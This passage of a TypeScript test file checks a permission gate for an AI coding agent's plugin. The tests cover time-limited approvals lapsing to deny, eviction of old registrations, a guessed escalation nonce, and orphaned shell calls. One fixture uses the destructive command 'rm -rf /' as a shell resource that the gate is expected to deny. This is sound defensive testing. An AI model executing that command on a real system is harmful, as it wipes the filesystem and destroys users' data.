    expect(p.effect).toBe("deny"); // reviewed deny preserved
  });

  it("TTL lapse restores fail-closed; teardown clears registrations", async () => {
    const h = harness(new FakeLlm([{ allow: true }]), {}, {}, { executeTtlMs: 5 });
    await execLiveStart(h);
    await new Promise((r) => setTimeout(r, 25));
    const p = nested("allow");
    await h.evaluate(p);
    expect(p.effect).toBe("deny");
    await execLiveStart(h, "cW");
    const cleanup = await h.ready;
    await cleanup();
    const q = nested("allow", "cW");
    await h.evaluate(q);
    expect(q.effect).toBe("deny");
  });

  it("cap evicts the OLDEST registration only; eviction is conservative (deny)", async () => {
    const h = harness(new FakeLlm([{ allow: true }]), {}, {}, { executeCap: 1 });
    await execLiveStart(h, "cA");
    await execLiveStart(h, "cB");
    const evicted = nested("allow", "cA");
    await h.evaluate(evicted);
    expect(evicted.effect).toBe("deny");
    const kept = nested("ask", "cB");
    await h.evaluate(kept);
    expect(kept.effect).toBe("ask");
  });

  it("a guessed escalation nonce stays denied while an execute is live", async () => {
    const h = harness(nope3());
    await execLiveStart(h);
    const spoof: any = { sessionID: "ses_1", action: `${PREFIX}deadbeef`, resources: [], source: { type: "tool", messageID: "msg_1", id: "cX" }, effect: "allow" };
    await h.evaluate(spoof);
    expect(spoof.effect).toBe("deny");
  });

  it("execute before-hook skips gating entirely: uncorrelated gated calls still deny", async () => {
    const h = harness(new FakeLlm([{ allow: true }]));
    await execLiveStart(h);
    const orphan: any = { sessionID: "ses_1", action: "shell", resources: ["rm -rf /"], effect: "allow" };
    await h.evaluate(orphan);
    expect(orphan.effect).toBe("deny");
  });
});

describe("v1 adapter unaffected", () => {
  it("v1 factory export intact", async () => {
    const mod = await import("../src/adapters/opencode.js");
    expect(typeof mod.createOpenCodePlugin).toBe("function");
  });
});
